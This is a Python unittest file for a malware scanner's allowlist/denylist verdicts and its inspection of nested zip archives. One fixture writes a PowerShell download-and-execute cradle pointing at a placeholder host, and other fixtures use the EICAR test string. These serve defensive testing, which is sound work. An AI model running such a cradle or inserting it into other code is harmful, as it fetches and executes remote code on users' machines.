"""Allowlist / denylist verdicts must override heuristics by content hash."""
import os
import sys
import tempfile
import unittest

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
if ROOT not in sys.path:
    sys.path.insert(0, ROOT)


class VerdictTests(unittest.TestCase):
    def setUp(self):
        import config

        self._saved = dict(config.load_config().get("file_verdicts") or {})
        cfg = config.load_config()
        cfg["file_verdicts"] = {}
        config.save_config(cfg)
        self.dir = tempfile.mkdtemp()
        self.path = os.path.join(self.dir, "sample.ps1")
        with open(self.path, "w", encoding="utf-8") as fh:
            fh.write('IEX (New-Object Net.WebClient).DownloadString("http://x")')

    def tearDown(self):
        import config

        cfg = config.load_config()
        cfg["file_verdicts"] = self._saved
        config.save_config(cfg)

    def test_trusted_overrides_heuristic(self):
        import verdicts
        from deep_system_scan import scan_file

        ok, _msg, sha = verdicts.set_for_path(self.path, "trusted")
        self.assertTrue(ok)
        self.assertEqual(len(sha), 64)
        result = scan_file(self.path)
        self.assertFalse(result["is_threat"])
        self.assertEqual(result["method"], "allowlist")

    def test_blocked_always_threat(self):
        import verdicts
        from deep_system_scan import scan_file

        clean = os.path.join(self.dir, "harmless.txt")
        with open(clean, "w", encoding="utf-8") as fh:
            fh.write("nothing to see here")
        ok, _msg, _sha = verdicts.set_for_path(clean, "blocked")
        self.assertTrue(ok)
        result = scan_file(clean)
        self.assertTrue(result["is_threat"])
        self.assertEqual(result["method"], "denylist")
        self.assertEqual(result["risk_score"], 100)

    def test_clear_removes_verdict(self):
        import verdicts

        ok, _msg, sha = verdicts.set_for_path(self.path, "trusted")
        self.assertTrue(ok)
        self.assertIsNotNone(verdicts.get(sha))
        ok, _ = verdicts.clear(sha)
        self.assertTrue(ok)
        self.assertIsNone(verdicts.get(sha))

    def test_export_import_roundtrip(self):
        import json

        import verdicts

        verdicts.set_for_path(self.path, "trusted")
        out = os.path.join(self.dir, "v.json")
        n = verdicts.export(out)
        self.assertGreaterEqual(n, 1)
        with open(out, encoding="utf-8") as fh:
            payload = json.load(fh)
        self.assertEqual(payload["format"], "aegis-verdicts-v1")
        imported, skipped = verdicts.import_file(out)
        self.assertGreaterEqual(imported, 1)
        self.assertEqual(skipped, 0)


class ArchiveInspectionTests(unittest.TestCase):
    def test_zip_member_threat_detected(self):
        import zipfile

        from deep_system_scan import scan_file

        eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
        d = tempfile.mkdtemp()
        zp = os.path.join(d, "bundle.zip")
        with zipfile.ZipFile(zp, "w") as zf:
            zf.writestr("readme.txt", "hello")
            zf.writestr("payload.com", eicar)
        result = scan_file(zp)
        self.assertTrue(result["is_threat"])
        self.assertIn("payload.com", result["archive"]["suspicious"])

    def test_nested_archive(self):
        import zipfile

        from archive_inspector import inspect_archive

        eicar = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-STANDARD-ANTIVIRUS-TEST-FILE!$H+H*"
        d = tempfile.mkdtemp()
        inner = os.path.join(d, "inner.zip")
        with zipfile.ZipFile(inner, "w") as zf:
            zf.writestr("deep.com", eicar)
        outer = os.path.join(d, "outer.zip")
        with zipfile.ZipFile(outer, "w") as zf:
            zf.write(inner, "nested/inner.zip")
        info = inspect_archive(outer)
        self.assertTrue(info["inspected"])
        self.assertEqual(len(info["nested_archives"]), 1)
        self.assertTrue(any("inner.zip!/deep.com" in m["name"] for m in info["suspicious_members"]))

    def test_clean_archive_not_flagged(self):
        import zipfile

        from deep_system_scan import scan_file

        d = tempfile.mkdtemp()
        zp = os.path.join(d, "clean.zip")
        with zipfile.ZipFile(zp, "w") as zf:
            zf.writestr("notes.txt", "nothing interesting")
        result = scan_file(zp)
        self.assertFalse(result["is_threat"])


if __name__ == "__main__":
    unittest.main()
